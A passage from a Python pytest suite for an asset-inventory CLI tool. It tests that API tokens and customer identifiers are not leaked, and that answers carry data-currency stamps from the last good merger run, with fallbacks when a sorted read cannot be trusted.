        env = {k: v for k, v in os.environ.items() if not k.startswith("MERIDIAN_")}
        env.update({"HOME": home, "USERPROFILE": home, "MERIDIAN_FQDN": fqdn,
                    "MERIDIAN_API_TOKEN": mod.reveal_token(stored)})
        env.pop("HOMEDRIVE", None)
        env.pop("HOMEPATH", None)
        proc = subprocess.run([sys.executable, MERIDIAN_PY, "connect"],
                              capture_output=True, text=True, timeout=60, env=env)
    out = json.loads(proc.stdout)
    check("state == connected", out.get("state"), "connected")
    check("assetCount is a number", isinstance(out.get("assetCount"), (int, float)), True)
    check("userCount is a number", isinstance(out.get("userCount"), (int, float)), True)
    # Token must never appear in full — only tokenLast4 (<= 4 chars) is allowed.
    blob = json.dumps(out)
    last4 = out.get("tokenLast4") or ""
    check("no token field longer than 4 chars", len(last4) <= 4, True)
    check("'api_token' key not leaked", "api_token" in blob, False)


@pytest.mark.live
def test_live_entities(m, monkeypatch, tmp_path):
    """The same no-identifiers-on-disk grep as offline, but against real customer data.

    A fixture can only prove the code hashes what the fixture gave it. This proves it against the real
    asset names a real stack returns -- which is the assertion that actually matters, and the same style
    as the existing live connector-credential checks.

    Writes to a temp directory, never the operator's real history: a test has no business appending to
    the trend data someone is accumulating, and `prune` does not exist until phase 5."""
    import tempfile as tf
    tmp = tf.mkdtemp(dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp)
    SALT = "live-test-salt-" + "0" * 48   # explicit, so nothing is written to the real config.json
    spec, problem = m.parse_entity_scope("top50:asset:Risk_Score")
    check("a live scope parses", problem, None)
    # Once WITH names, in memory only, purely to learn what must not appear on disk.
    named = m.capture_entities(spec, SALT, with_names=True)
    identifiers = [k for k in named["scores"]]
    check("the live stack returned identifiable assets", len(identifiers) > 0, True)
    # Then the default path, which is what gets written.
    ents = m.capture_entities(spec, SALT)
    m.append_snapshot(m.snapshot_record({"stack": m.load_config()[0]}, None, ents))
    blob = open(m._snapshots_path(), encoding="utf-8-sig").read()
    leaked = [i for i in identifiers if i and str(i) in blob]
    check("NO real customer identifier is in the written history", leaked, [])
    check("...nor the identity field name", "Asset_Name" in blob, False)
    check("...nor the salt", SALT in blob, False)
    check("the saltId IS recorded, so a diff can check compatibility", m.salt_id(SALT) in blob, True)
    check("every id is a 16-char hash", all(len(k) == 16 for k in ents["scores"]), True)
    # The hashes must be exactly the hash of the real identifiers -- same entity across time.
    expected = {m.hash_entity(SALT, i) for i in identifiers}
    check("...and each is the hash of a real identifier", set(ents["scores"]) <= expected, True)
    check("counts agree between the two captures", ents["count"], named["count"])
    check("a cutoff score was recorded", isinstance(ents.get("cutoffScore"), float), True)


def test_data_currency(m, monkeypatch, tmp_path, capsys):
    """Every answer is tied to the LDG rebuild it came from (design/data-currency.md, phase 1).

    The LDG changes only when a merger run completes, so the stamp is the last completed, non-failed
    merger run -- never the query time, never the latest ingest. The load-bearing negatives: an
    unreadable stamp is `unknown` (never "current", never "now"), a failed merge is skipped rather
    than trusted, a renamed merger fails loudly and names itself, and a query that straddles a
    rebuild is not an answer.
    """
    import tempfile
    tmp = tempfile.mkdtemp(prefix="currency-", dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "_CFG_CACHE",
                        ("s.example", "tok", None))  # configured, so ldg_rebuild reaches call()
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))

    T0 = 1790244732                               # 2026-09-24T10:12:12Z, a real merger end_time
    ISO0 = "2026-09-24T10:12:12Z"
    DAY = 86400
    ASSET, USER = "Lucidum Asset Merger", "Lucidum User Merger"

    def run(name, end, status="Warning", dag=None, platform="ML-ENGINE"):
        return {"platform": platform, "bridge_name": name, "status": status, "end_time": end,
                "_time": end * 1000, "_utc": time.strftime("%Y-%m-%dT%H:%M:%S.000+00:00", time.gmtime(end)),
                "dag_run_id": dag or "scheduled__%d" % end}

    def filler(n, end):
        return [run("some_connector", end - i, "Success", platform="api") for i in range(n)]

    served = {"calls": 0, "endpoints": []}

    def serve(pages, fail=None, sort="honour"):
        """`pages` are the TIME-sorted pages. A platform-sorted request is answered per `sort`:
        honour (sort every row by platform asc, _time desc, and page by the requested size), ignore
        (serve the time-sorted pages, as a server dropping the parameter would), oldest (every row
        oldest first), platform-only (grouped by platform, times ascending inside), or error."""
        served["calls"] = 0
        served["endpoints"] = []
        rows = [r for pg in pages for r in pg]

        def fake(method, endpoint, body=None, retries=1):
            served["calls"] += 1
            served["endpoints"].append(endpoint)
            if fail:
                raise RuntimeError(fail)
            p = int(re.search(r"[?&]page=(\d+)", endpoint).group(1))
            if "sort=platform%2Casc" in endpoint and isinstance(sort, list):
                return {"content": sort if p == 0 else [], "totalPages": 1}
            if "sort=platform%2Casc" in endpoint and sort != "ignore":
                if sort == "error":
                    raise RuntimeError("HTTP 400: unsupported sort")
                size = int(re.search(r"[?&]size=(\d+)", endpoint).group(1))
                key = {"honour": lambda r: (r.get("platform") is None, r.get("platform") or "", -r["_time"]),
                       "oldest": lambda r: r["_time"],
                       "platform-only": lambda r: (r.get("platform") is None, r.get("platform") or "", r["_time"])}[sort]
                ordered = sorted(rows, key=key)
                return {"content": ordered[p * size:(p + 1) * size], "totalPages": -(-len(ordered) // size)}
            check_sort = "sort=_time%2Cdesc" in endpoint
            return {"content": pages[p] if p < len(pages) and check_sort else [], "totalPages": len(pages)}
        monkeypatch.setattr(m, "call", fake)

    monkeypatch.setenv("MERIDIAN_NO_CACHE", "1")
    check("the merger names are pinned exactly (a rename is a visible test change)",
          m.LDG_MERGERS, (("asset", ASSET), ("user", USER)))

    # --- found on page 0: one call, end_time as the stamp -----------------------------------
    serve([filler(3, T0 + 50) + [run(ASSET, T0, dag="d1"), run(USER, T0, dag="d1")] + filler(5, T0)])
    s = m.ldg_rebuild()
    check("newest page holds both mergers: one call", (s["apiCalls"], served["calls"]), (1, 1))
    check("...the platform-sorted read, 20 rows, both sort keys",
          (s.get("runsSort"), "sortFallback" in s,
           all(k in served["endpoints"][0] for k in ("size=20&", "sort=platform%2Casc&sort=_time%2Cdesc"))),
          ("platform", False, True))
    check("stamp is end_time, as ISO UTC", (s["asset"].get("rebuiltUtc"), s["user"].get("rebuiltUtc")), (ISO0, ISO0))
    check("...carrying the pipeline run that produced it", s["asset"].get("dagRunId"), "d1")
    check("a Warning merge is a rebuild, not a failure", "lastRebuildFailed" in s["asset"], False)

    # --- found deeper: pages until both are seen ---------------------------------------------
    time_pages = [filler(4, T0 + 90), filler(4, T0 + 80), [run(ASSET, T0), run(USER, T0)]]
    serve(time_pages)
    s = m.ldg_rebuild()
    check("mergers three time-sorted pages deep: one platform-sorted call",
          (s["apiCalls"], s["asset"].get("rebuiltUtc"), s["runsSort"]), (1, ISO0, "platform"))
    serve(time_pages, sort="error")
    s = m.ldg_rebuild()
    check("a refused sort falls back: mergers on time page 2 are found on page 2",
          (s["apiCalls"], s["asset"].get("rebuiltUtc"), s["runsSort"]), (3, ISO0, "time"))
    check("...saying why the cheap read wasn't used", "failed" in s.get("sortFallback", ""), True)

    # --- missing within the cap: unknown with a reason, never a timestamp -------------------
    pages = [filler(4, T0 + 900 - 10 * i) for i in range(10)]
    pages[0] = pages[0] + [run(ASSET, T0)]
    serve(pages)
    s = m.ldg_rebuild()
    check("a merger absent from the newest pages stops at the cap (after the sorted read hands over)",
          s["apiCalls"], 1 + m.LDG_REBUILD_MAX_PAGES)
    check("...the sorted read never decides an unknown: it names the table it couldn't stamp",
          (s["runsSort"], "no good run for user" in s.get("sortFallback", "")), ("time", True))
    check("...its table is unknown, with a reason", ("unknown" in s["user"], "rebuiltUtc" in s["user"]), (True, False))
    check("...naming the merger it looked for", USER in s["user"]["unknown"], True)
    check("...while the table that WAS found keeps its stamp", s["asset"].get("rebuiltUtc"), ISO0)

    # --- renamed: loud, and names what it found ----------------------------------------------
    serve([[run("Meridian Asset Merger", T0), run(USER, T0)]])
    s = m.ldg_rebuild()
    check("a renamed merger is unknown, not absorbed", "rebuiltUtc" in s["asset"], False)
    check("...and the reason names the unexpected bridge", "'Meridian Asset Merger'" in s["asset"]["unknown"], True)
    check("...and says it may have been renamed", "renamed" in s["asset"]["unknown"], True)
    check("...and the result lists it", s.get("unexpectedMergers"), ["Meridian Asset Merger"])
    check("the unchanged merger still stamps", s["user"].get("rebuiltUtc"), ISO0)

    # --- failed runs are skipped; the previous good one is the stamp -------------------------
    for status in ("Error", "FAILED", "Warning&Error", ""):
        pages = [[run(ASSET, T0 + DAY, status, dag="bad"), run(USER, T0 + DAY, dag="good-u")] + filler(3, T0 + DAY)]
        pages += [filler(4, T0 + DAY - 100 * i) for i in range(1, 4)]
        pages += [[run(ASSET, T0, "Success", dag="good-a")]]
        for mode, calls in (("honour", 1), ("error", 5)):
            serve(pages, sort=mode)
            s = m.ldg_rebuild()
            check("newest asset merge %r (%s): stamps the earlier good run" % (status, mode),
                  s["asset"].get("rebuiltUtc"), ISO0)
            check("...flags the failed one with its status %r (%s)" % (status, mode),
                  (s["asset"].get("lastRebuildFailed") or {}).get("status"), status)
            check("...in %d call(s) (%r, %s)" % (calls, status, mode), s["apiCalls"], calls)
    check("a Warning newest run stamps itself",
          (s["user"].get("rebuiltUtc"), "lastRebuildFailed" in s["user"]),
          (time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(T0 + DAY)), False))

    # --- failed with no earlier success: unknown at the rate-limit backstop -----------------
    pages = [[run(ASSET, T0 + DAY, "Error"), run(USER, T0 + DAY)]]
    pages += [filler(2, T0 + DAY - 10 * i) for i in range(1, 40)]
    serve(pages)
    s = m.ldg_rebuild()
    check("a failed newest run with no earlier success stops at the backstop",
          s["apiCalls"], 1 + m.LDG_REBUILD_FAILED_MAX_PAGES)
    check("...and is unknown, saying the newest run failed",
          ("rebuiltUtc" in s["asset"], "failed" in s["asset"].get("unknown", "")), (False, True))

    # --- the failed-run search is paid once per failed run -----------------------------------
    monkeypatch.delenv("MERIDIAN_NO_CACHE", raising=False)
    m.drop_rescache()
    pages = [[run(ASSET, T0 + DAY, "Error", dag="bad1"), run(USER, T0 + DAY)]]
    pages += [filler(3, T0 + DAY - 100 * i) for i in range(1, 6)] + [[run(ASSET, T0, "Success", dag="ok0")]]
    serve(pages, sort="error")    # the cache serves the time-sorted search, which pages back
    first = m.ldg_rebuild()
    second = m.ldg_rebuild()
    check("the backwards search runs once", first["apiCalls"] > 1, True)
    check("...and the next check costs one call", second["apiCalls"], 1)
    check("...with the same stamp and the failure still flagged",
          (second["asset"].get("rebuiltUtc"), (second["asset"].get("lastRebuildFailed") or {}).get("dagRunId")),
          (ISO0, "bad1"))
    pages[0] = [run(ASSET, T0 + 2 * DAY, "Error", dag="bad2"), run(USER, T0 + 2 * DAY)]
    serve(pages, sort="error")
    third = m.ldg_rebuild()
    check("a NEW failed run is a new key: the search runs again", third["apiCalls"] > 1, True)
    monkeypatch.setenv("MERIDIAN_NO_CACHE", "1")

    # --- the platform-sorted read is trusted only when its order checks out ---------------------
    # Old good merges, a newer good one, and other platforms' runs in between. The right stamp is
    # always the newest good merge (T0); each broken order must fall back and still find it.
    mixed = [[run(ASSET, T0 - DAY * k, dag="d%d" % k), run(USER, T0 - DAY * k, dag="d%d" % k)]
             + filler(3, T0 - DAY * k + 500) for k in range(3)]
    mixed[0] += [run("x", T0 + 900, "Success", platform="action")]
    for mode, why in (("oldest", "runs came back out of time order"),
                      ("platform-only", "'ML-ENGINE' runs came back out of time order"),
                      ("ignore", "platforms came back out of order"), ("error", "failed")):
        serve(mixed, sort=mode)
        s = m.ldg_rebuild()
        check("sort %r: not trusted, falls back to the time read" % mode,
              (s.get("runsSort"), why in s.get("sortFallback", "")), ("time", True))
        check("...and still stamps the newest good merge, not an older one (%s)" % mode,
              (s["asset"].get("rebuiltUtc"), s["user"].get("rebuiltUtc")), (ISO0, ISO0))
    serve(mixed)
    s = m.ldg_rebuild()
    check("the same runs, honestly sorted: trusted, newest good merge, one call",
          (s.get("runsSort"), s["asset"].get("rebuiltUtc"), s["apiCalls"]), ("platform", ISO0, 1))

    # Oldest first, and built to pass both order checks: one old merge's two rows (equal times),
    # then one row each of three other platforms, ascending. Nothing on it shows a time sort was
    # applied, so it must not answer -- trusted, it would stamp the merge a day before the latest.
    liar = [run(ASSET, T0 - DAY, dag="old"), run(USER, T0 - DAY, dag="old")]
    liar += [run("x", T0 - DAY + 60 * i, "Success", platform=p) for i, p in enumerate(("b", "c", "d"), 1)]
    serve([[run(ASSET, T0, dag="new"), run(USER, T0, dag="new")] + filler(3, T0 - 10)], sort=liar)
    s = m.ldg_rebuild()
    check("an oldest-first page that passes both order checks: not trusted without a descending pair",
          (s.get("runsSort"), "no sign" in s.get("sortFallback", ""), s["asset"].get("rebuiltUtc")),
          ("time", True, ISO0))

    # Merger rows rising in time, with a descending pair elsewhere so the evidence rule is met, and
    # the real newest merge off the page. Only the within-platform time check stands between this
    # and a stamp two days old.
    rising = [run(ASSET, T0 - 2 * DAY), run(USER, T0 - 2 * DAY), run(ASSET, T0 - DAY), run(USER, T0 - DAY)]
    rising += [run("x", T0 + 3, "Success", platform="api"), run("x", T0 + 2, "Success", platform="api")]
    serve([[run(ASSET, T0), run(USER, T0)] + filler(3, T0 - 10)], sort=rising)
    s = m.ldg_rebuild()
    check("merger runs rising in time: not trusted, and the newest merge is still the stamp",
          ("'ML-ENGINE' runs came back out of time order" in s.get("sortFallback", ""),
           s["asset"].get("rebuiltUtc")), (True, ISO0))

    # A row with no platform sorts last; one appearing before a platform means the order is wrong.
    serve([[{"bridge_name": "y", "_time": T0 * 1000 + 5}] + [run(ASSET, T0), run(USER, T0)]], sort="ignore")
    s = m.ldg_rebuild()
    check("a platform-less row ahead of the mergers: not trusted",
          ("out of order" in s.get("sortFallback", ""), s["asset"].get("rebuiltUtc")), (True, ISO0))

    # A merger with no _time can't be checked against the sort, so it can't vouch for the order.
    bare = run(ASSET, T0)
    bare.pop("_time")
    serve([[bare, run(USER, T0)]], sort="ignore")
    s = m.ldg_rebuild()
    check("a merger run with no _time: not trusted, still stamped by the time read",
          ("no _time" in s.get("sortFallback", ""), s["asset"].get("rebuiltUtc")), (True, ISO0))

    # A 4-hour stack with a run of failed asset merges: the ML-ENGINE group spans sorted pages,
    # and the sorted read pages through it to the last good one.
    runs = [run(ASSET, T0 + 3600 * k, "Error", dag="bad%d" % k) for k in range(1, 26)]
    runs += [run(USER, T0 + 3600 * k, dag="u%d" % k) for k in range(1, 26)]
    runs += [run(ASSET, T0, "Success", dag="ok")] + filler(5, T0 - 10)
    runs.sort(key=lambda r: -r["_time"])
    serve([runs])
    s = m.ldg_rebuild()
    check("the ML-ENGINE group spans pages: the sorted read pages to the last good merge",
          (s.get("runsSort"), s["asset"].get("rebuiltUtc"), s["apiCalls"],
           (s["asset"].get("lastRebuildFailed") or {}).get("dagRunId")),
          ("platform", ISO0, 3, "bad25"))

    # --- summary --by's scope index: what makes a guaranteed miss knowable before the stamp ------
    monkeypatch.delenv("MERIDIAN_NO_CACHE", raising=False)
    m.drop_rescache()
    sc = m._summary_scope("asset", "Risk_Level", [])
    check("scope index: no entry is a guaranteed miss", m.rescache_scope_live("summary_by", 900, sc), False)
    m.summary_cache_put({"complete": True, "groups": []}, "asset", "Risk_Level", [], ISO0)
    check("...an entry for the scope, under any rebuild, may hit", m.rescache_scope_live("summary_by", 900, sc), True)
    check("...but not for another scope",
          m.rescache_scope_live("summary_by", 900, m._summary_scope("asset", "OS", [])), False)
    check("...nor once it has expired", m.rescache_scope_live("summary_by", 0, sc), False)
    check("...and it is the entry summarize_by reads under that stamp",
          m.rescache_get("summary_by", 900, table="asset", by="Risk_Level", where=[], rebuilt=ISO0)[0],
          {"complete": True, "groups": []})
    m.summary_cache_put({"groups": []}, "asset", "Owner", [], ISO0)
    check("...an unanswered coverage check is still not cached",
          m.rescache_scope_live("summary_by", 900, m._summary_scope("asset", "Owner", [])), False)
    m.rescache_put("summary_by", {"groups": []}, table="asset", by="OS", where=[], rebuilt=ISO0)
    check("...an entry written before scopes existed might be the one, so it may hit",
          m.rescache_scope_live("summary_by", 900, m._summary_scope("asset", "OS", [])), True)
    m.drop_rescache()
    monkeypatch.setenv("MERIDIAN_NO_CACHE", "1")
    check("...and a disabled cache is always a guaranteed miss", m.rescache_scope_live("summary_by", 900, sc), False)

    # --- never raises; unconfigured makes no call ---------------------------------------------
    serve([], fail="HTTP 403: Forbidden")
    s = m.ldg_rebuild()
    check("an unreadable endpoint is unknown for both tables, not an exception",
          ("could not read" in s["asset"].get("unknown", ""), "rebuiltUtc" in s["user"]), (True, False))
    serve([[run(ASSET, T0), run(USER, T0)]])
    # Isolated from THIS machine: with only _CFG_CACHE cleared, an operator's real
    # ~/.meridian/config.json made the stack "configured" and this passed in CI only.
    monkeypatch.setattr(m, "_CFG_CACHE", None)
    monkeypatch.setattr(m, "CFG_PATH", os.path.join(tmp, "no-such-config.json"))
    s = m.ldg_rebuild()
    check("unconfigured: unknown, and no network call",
          (s["asset"].get("unknown"), served["calls"]), ("no stack is configured", 0))
    monkeypatch.setattr(m, "_CFG_CACHE", ("s.example", "tok", None))

    # --- _merger_end ----------------------------------------------------------------------------
    r = run(ASSET, T0)
    r["_utc"] = "2026-09-24T10:30:00.000+00:00"
    check("end_time wins over _utc when they disagree", m._merger_end(r)[1], ISO0)
    r.pop("end_time")
    check("_utc is the fallback without end_time", m._merger_end(r)[1], "2026-09-24T10:30:00Z")
    check("milliseconds are tolerated", m._merger_end({"end_time": T0 * 1000})[1], ISO0)
    check("an undatable run is None, not now", m._merger_end({"_utc": "yesterday"}), (None, None))

    # --- data_currency -------------------------------------------------------------------------
    a = {"rebuiltUtc": ISO0, "dagRunId": "d1"}
    u = {"rebuiltUtc": ISO0, "dagRunId": "d1"}
    cur = m.data_currency({"asset": a, "user": u}, ["asset", "user"])
    check("both known: current, both stamped",
          (cur["class"], cur.get("ldgRebuiltUtc")), ("current", {"asset": ISO0, "user": ISO0}))
    check("...with the query time beside it, not instead of it", bool(cur.get("queriedUtc")), True)
    check("...and no split", "mergersSplit" in cur, False)
    split = m.data_currency({"asset": a, "user": dict(u, dagRunId="d0")}, ["asset", "user"])
    check("two pipeline runs: mergersSplit", split.get("mergersSplit"), True)
    unk = m.data_currency({"asset": a, "user": {"unknown": "no run"}}, ["asset", "user"])
    check("one table unknown: the answer is unknown, never current",
          (unk["class"], "ldgRebuiltUtc" in unk, "no run" in unk.get("reason", "")), ("unknown", False, True))
    check("a table the answer doesn't use doesn't taint it",
          m.data_currency({"asset": a, "user": {"unknown": "x"}}, ["asset"])["class"], "current")
    check("an empty stamp is unknown", m.data_currency({}, ["asset"])["class"], "unknown")
    same = m.data_currency({"asset": a}, ["asset"], after={"asset": dict(a)})
    check("re-read unchanged: current", same["class"], "current")
    moved = m.data_currency({"asset": a}, ["asset"], after={"asset": {"rebuiltUtc": "2026-09-24T14:05:00Z"}})
    check("rebuilt mid-query: unknown with rebuildDuringQuery",
          (moved["class"], moved.get("rebuildDuringQuery"), "Re-run" in moved.get("reason", "")),
          ("unknown", True, True))
    unread = m.data_currency({"asset": a}, ["asset"], after={"asset": {"unknown": "HTTP 500"}})
    check("re-read failed: unknown (a mid-query rebuild can't be ruled out)", unread["class"], "unknown")
    check("unexpected mergers travel into the block",
          m.data_currency({"asset": a, "unexpectedMergers": ["X"]}, ["asset"]).get("unexpectedMergers"), ["X"])
    check("label form: absolute, 24-hour, UTC spelled out",
          m.currency_label_utc(ISO0), "2026-09-24 10:12 UTC")

    # --- with_currency ---------------------------------------------------------------------
    reads = []
    stamp = {"asset": dict(a), "user": dict(u)}
    monkeypatch.setattr(m, "ldg_rebuild", lambda: reads.append(1) or stamp)
    got = m.with_currency(["asset"], lambda: {"rows": []})
    check("with_currency stamps the result, one read", (got["dataCurrency"]["class"], len(reads)), ("current", 1))
    reads.clear()
    m.with_currency(["asset"], lambda: {"rows": []}, straddle=True)
    check("straddle re-reads after the query", len(reads), 2)
    try:
        m.with_currency(["asset"], lambda: (_ for _ in ()).throw(ValueError("boom")))
        raised = False
    except ValueError:
        raised = True
    check("a failing verb still fails (not swallowed into a stamped non-answer)", raised, True)

    # --- every data verb emits dataCurrency ---------------------------------------------------
    monkeypatch.setattr(m, "top_n", lambda *a_, **k: {"top": []})
    monkeypatch.setattr(m, "list_records", lambda a_: {"rows": [], "totalRecords": 0})
    monkeypatch.setattr(m, "summarize_by", lambda *a_, **k: {"groups": [], "rebuiltSeen": k.get("rebuilt")})
    monkeypatch.setattr(m, "stack_metrics", lambda: {"metrics": {"assetCount": 1, "avg30DaysAssetCount": 1}})
    monkeypatch.setattr(m, "build_profile", lambda *a_, **k: {"type": "user", "stability": {}})
    monkeypatch.setattr(m, "hr_sources", lambda **k: {"state": "has_data"})
    monkeypatch.setattr(m, "summarize_connectors", lambda *a_, **k: {"summary": {}})
    monkeypatch.setattr(m, "diagnose_connection", lambda: {"state": "connected"})
    monkeypatch.setattr(m, "take_snapshot", lambda **k: {"written": True})

    class NS:
        def __init__(self, **kw):
            self.__dict__.update(kw)

    def out_of(fn, ns):
        fn(ns)
        buf = capsys.readouterr().out
        return json.loads(buf)

    verbs = {
        "top": (m.cmd_top, NS(table="asset", field="Risk_Score", top=5, where=None, select=None)),
        "list": (m.cmd_list, NS(table="asset", where=None, select=None, all=False, limit=50, count_only=False)),
        "list --count-only": (m.cmd_list, NS(table="user", where=None, select=None, all=False, limit=50, count_only=True)),
        "summary --by": (m.cmd_summary, NS(metrics=False, by="Risk_Level", table="asset", where=None)),
        "summary --metrics": (m.cmd_summary, NS(metrics=True, by=None, table="asset", where=None)),
        "profile": (m.cmd_profile, NS(name="x", type="user")),
        "compare": (m.cmd_compare, NS(name1="x", name2="y", type="user")),
        "hr": (m.cmd_hr, NS(refresh=False)),
        "connectors": (m.cmd_connectors, NS(max_failures=12, max_other=15, full=False, max_warnings=12,
                                            max_detail=10, refresh=False)),
        "connect": (m.cmd_connect, NS(with_connectors=False)),
        "connect --with-connectors": (m.cmd_connect, NS(with_connectors=True, refresh=False, coverage_full=True)),
        "digest": (m.cmd_digest, NS(table="asset", by=None, field="Risk_Score", top=5, snapshot=False)),
        "asof": (m.cmd_asof, NS()),
    }
    outs = {}
    # A cache entry MIGHT answer summary --by, so it takes the serial path: stamp first, as the key.
    monkeypatch.setattr(m, "rescache_scope_live", lambda *a_, **k: True)
    for label, (fn, ns) in verbs.items():
        outs[label] = out_of(fn, ns)
        check("%s carries dataCurrency, current" % label,
              (outs[label].get("dataCurrency") or {}).get("class"), "current")
    check("summary --by keys its cache on the stamp", outs["summary --by"].get("rebuiltSeen"), ISO0)
    check("summary --metrics labels the 30-day averages historical",
          (outs["summary --metrics"]["dataCurrency"].get("sections") or {})
          .get("metrics.avg30DaysAssetCount", {}).get("class"), "historical")
    check("a user profile labels its change-log verdict historical",
          outs["profile"]["dataCurrency"].get("sections", {}).get("stability", {}).get("class"), "historical")
    check("compare labels both sides' change-log verdicts",
          sorted(outs["compare"]["dataCurrency"].get("sections", {})),
          ["profileA.stability", "profileB.stability"])
    check("digest labels its headline averages historical",
          "headline.assets30DayAvg" in outs["digest"]["dataCurrency"].get("sections", {}), True)
    check("asof speaks the label form",
          outs["asof"].get("message"), "Data as of 2026-09-24 10:12 UTC (latest Meridian rebuild)")
    monkeypatch.setattr(m, "diagnose_connection", lambda: {"state": "auth_error"})
    check("a failed connect carries no currency claim",
          "dataCurrency" in out_of(m.cmd_connect, NS(with_connectors=False)), False)

    # summary --by: a cache hit made no calls, so there is nothing to straddle
    reads.clear()
    monkeypatch.setattr(m, "summarize_by", lambda *a_, **k: {"groups": [], "fromCache": True})
    out_of(m.cmd_summary, NS(metrics=False, by="Risk_Level", table="asset", where=None))
    check("a cached breakdown reads the stamp once", len(reads), 1)
    reads.clear()
    monkeypatch.setattr(m, "summarize_by", lambda *a_, **k: {"groups": []})
    out_of(m.cmd_summary, NS(metrics=False, by="Risk_Level", table="asset", where=None))
    check("a computed breakdown re-reads it after", len(reads), 2)

    # summary --by with nothing cached for that scope: a guaranteed miss, so the stamp is read
    # beside the work and the entry written after, under the stamp, only if no rebuild landed.
    monkeypatch.setattr(m, "rescache_scope_live", lambda *a_, **k: False)
    puts, seen = [], {}
    monkeypatch.setattr(m, "summary_cache_put", lambda out, table, by, where, rebuilt: puts.append(rebuilt))
    monkeypatch.setattr(m, "summarize_by", lambda *a_, **k: seen.update(k) or {"groups": []})
    reads.clear()
    o = out_of(m.cmd_summary, NS(metrics=False, by="Risk_Level", table="asset", where=None))
    check("no entry can answer: the breakdown runs unkeyed, bypassing the cache read",
          (seen.get("refresh"), seen.get("rebuilt")), (True, None))
    check("...the stamp is read beside it and re-read after", len(reads), 2)
    check("...the answer is current", (o.get("dataCurrency") or {}).get("class"), "current")
    check("...and cached under the stamp it was read with", puts, [ISO0])
    moved = {"asset": dict(a, rebuiltUtc="2026-09-25T10:00:00Z"), "user": dict(u)}
    seq = [stamp, moved]
    monkeypatch.setattr(m, "ldg_rebuild", lambda: (reads.append(1), seq[min(len(reads) - 1, 1)])[1])
    puts.clear()
    reads.clear()
    o = out_of(m.cmd_summary, NS(metrics=False, by="Risk_Level", table="asset", where=None))
    check("a rebuild during it: flagged, and NOT cached",
          ((o.get("dataCurrency") or {}).get("rebuildDuringQuery"), puts), (True, []))
    monkeypatch.setattr(m, "ldg_rebuild", lambda: reads.append(1) or stamp)

    # Every top-level verb is classified, so a new one fails here until someone decides.
    src = open(MERIDIAN_PY, encoding="utf-8").read()
    declared = set(re.findall(r'\bsub\.add_parser\("([a-z-]+)"', src))
    stamped = {"top", "list", "summary", "profile", "compare", "hr", "controls", "worklist", "connectors",
               "connect", "digest", "asof"}
    # Not LDG reads: config, metadata, diagnostics, updates, rendering of an input file, and the raw
    # passthrough (SKILL.md treats `api` output as currency-unknown). The local-history verbs are
    # historical by definition and get their own labels in phase 2 of design/data-currency.md.
    not_ldg = {"api", "refresh-fields", "labels", "check", "selfupdate", "stacks", "report"}
    # `schedule` writes snapshots and reads its own heartbeat: local history, like `snapshot`.
    history = {"snapshot", "snapshots", "trend", "metrics", "alerts", "schedule"}
    check("every verb is classified for data currency",
          sorted(declared - stamped - not_ldg - history), [])
    check("...and nothing classified has been removed", sorted((stamped | not_ldg | history) - declared), [])


@pytest.mark.live
def test_live_currency(m):
    """The facts design/data-currency.md rests on, re-checked on whichever stack the suite runs against.

    The merger-name check is a FAILING TEST BY DESIGN. The names are stable by platform contract, so
    an ML-ENGINE run under any other name means the platform changed and LDG_MERGERS needs a release.
    Don't add a tolerance or a skip: this failing is the whole mechanism, and CLAUDE.md makes `--live`
    a required release step so a rename is caught before a release ships rather than by a user.
    """
    proc = subprocess.run([sys.executable, MERIDIAN_PY, "asof"], capture_output=True, text=True, timeout=120)
    out = json.loads(proc.stdout)
    cur = out.get("dataCurrency") or {}
    check("asof: current, both tables stamped", (cur.get("class"), sorted(cur.get("ldgRebuiltUtc") or {})),
          ("current", ["asset", "user"]))
    iso = r"^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ$"
    check("...as ISO UTC", all(re.match(iso, v or "") for v in (cur.get("ldgRebuiltUtc") or {}).values()), True)

    # The platform-sorted read against the time-sorted one, on the real stack. Falling back is correct
    # behaviour, so a failure of the first check is not a wrong answer -- it means the cheap read has
    # stopped being used here (see `sortFallback`), which is worth knowing before a release, not after.
    fast = m.ldg_rebuild()
    slow = m._ldg_stamp(m._ldg_scan(False))
    check("the platform-sorted stamp read is used on this stack",
          (fast.get("runsSort"), fast.get("sortFallback")), ("platform", None))
    check("...and stamps exactly what the time-sorted read does",
          [(fast.get(t) or {}).get("rebuiltUtc") for t, _ in m.LDG_MERGERS],
          [(slow.get(t) or {}).get("rebuiltUtc") for t, _ in m.LDG_MERGERS])

    rows = []
    for p in range(m.LDG_REBUILD_MAX_PAGES):
        r = m.call("GET", "/CMDB/v2/system/metrics/connector?size=%d&page=%d&sort=_time%%2Cdesc"
                   % (m.LDG_REBUILD_PAGE_SIZE, p), retries=0)
        rows += [x for x in (r.get("content") or []) if x.get("platform") == "ML-ENGINE"]
    pinned = {n for _, n in m.LDG_MERGERS}
    seen = {x.get("bridge_name") for x in rows}
    check("every ML-ENGINE run carries a pinned merger name (a rename needs a skill release)",
          sorted(str(s) for s in seen - pinned), [])
    check("...and both pinned mergers are present", sorted(pinned - seen), [])

    # Rebuild = LDG: the newest non-failed merger's output equals the LDG's own current count.
    metrics = m.call("GET", "/CMDB/v2/system/metrics/data", retries=0)
    for table, name, key in (("asset", m.LDG_MERGERS[0][1], "assetCount"), ("user", m.LDG_MERGERS[1][1], "userCount")):
        good = [x for x in rows if x.get("bridge_name") == name and m._run_health(x.get("status")) not in ("fail", "unknown")]
        good.sort(key=lambda x: m._merger_end(x)[0] or 0, reverse=True)
        check("%s merger output_records == the LDG's %s" % (table, key),
              good[0].get("output_records") if good else None, metrics.get(key))


def test_historical_labels(m, monkeypatch, tmp_path):
    """History-reading verbs say they are historical, and a trend's data point is an LDG rebuild.

    Phase 2 of design/data-currency.md. The load-bearing claims: (1) a history with no rebuild stamps
    -- all of it before v2.27.0 -- behaves exactly as it did, checked against a reference copy of the
    old per-date rule rather than a restatement of it; (2) a stamped once-a-day history gives the same
    trend; (3) the two cases the old rule got wrong are now right -- several rebuilds on one date are
    several points, and one rebuild seen on two dates is ONE point, not a flat segment; (4) nothing read
    back from local snapshots is ever labelled current.
    """
    import contextlib
    import io
    import tempfile

    def stamped(rec, *utc):
        rec = dict(rec)
        rec["ldgRebuiltUtc"] = {"asset": utc[0], "user": utc[-1]}
        return rec

    def old_rule(recs):
        """design/trends.md's rule before v2.27.0, verbatim in effect: one point per stackDate, last
